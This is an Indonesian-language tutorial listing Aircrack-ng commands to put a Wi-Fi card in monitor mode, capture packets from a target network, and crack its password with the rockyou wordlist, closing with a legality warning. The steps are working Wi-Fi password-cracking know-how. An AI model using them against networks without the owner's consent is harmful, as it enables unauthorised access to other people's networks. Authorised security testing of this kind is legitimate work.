Aircrack-ng adalah alat populer untuk menguji keamanan jaringan Wi-Fi. Berikut adalah beberapa perintah dasar untuk menggunakan Aircrack-ng:

### 1. **Mulai Mode Monitor**
   Sebelum menggunakan Aircrack-ng, interface Wi-Fi perlu berada dalam mode monitor.
   ```bash
   sudo airmon-ng start wlan0
   ```
   *Gantilah `wlan0` dengan nama interface Wi-Fi kamu.*

### 2. **Scan Jaringan Wi-Fi**
   Gunakan `airodump-ng` untuk memindai jaringan di sekitar:
   ```bash
   sudo airodump-ng wlan0mon
   ```
   *Gantilah `wlan0mon` dengan interface yang telah masuk mode monitor.*

### 3. **Tangkap Paket di Jaringan Target**
   Setelah menemukan jaringan target, tangkap paket dari jaringan tersebut menggunakan perintah ini:
   ```bash
   sudo airodump-ng -c <channel> --bssid <BSSID> -w <output_file> wlan0mon
   ```
   - `-c <channel>`: Saluran jaringan target.
   - `--bssid <BSSID>`: Alamat MAC jaringan target.
   - `-w <output_file>`: Nama file untuk menyimpan tangkapan paket.
   
   Contoh:
   ```bash
   sudo airodump-ng -c 6 --bssid 00:11:22:33:44:55 -w capture wlan0mon
   ```

### 4. **Gunakan Aircrack-ng untuk Memecahkan Kata Sandi**
   Setelah mendapatkan file `.cap` (tangkapan paket), gunakan Aircrack-ng untuk memecahkan kata sandi dengan file wordlist:
   ```bash
   sudo aircrack-ng -w <wordlist> -b <BSSID> <capture_file>.cap
   ```
   - `-w <wordlist>`: Path ke file wordlist (misalnya, `/usr/share/wordlists/rockyou.txt`).
   - `-b <BSSID>`: Alamat MAC jaringan target.
   - `<capture_file>.cap`: Nama file hasil tangkapan paket.

   Contoh:
   ```bash
   sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt -b 00:11:22:33:44:55 capture.cap
   ```

### 5. **Hentikan Mode Monitor**
   Setelah selesai, keluar dari mode monitor:
   ```bash
   sudo airmon-ng stop wlan0mon
   ```

> **Catatan**: Penggunaan Aircrack-ng pada jaringan tanpa izin pemilik adalah ilegal. Pastikan kamu hanya menggunakan alat ini untuk tujuan keamanan pada jaringan milik sendiri atau jaringan yang kamu punya izin untuk uji coba.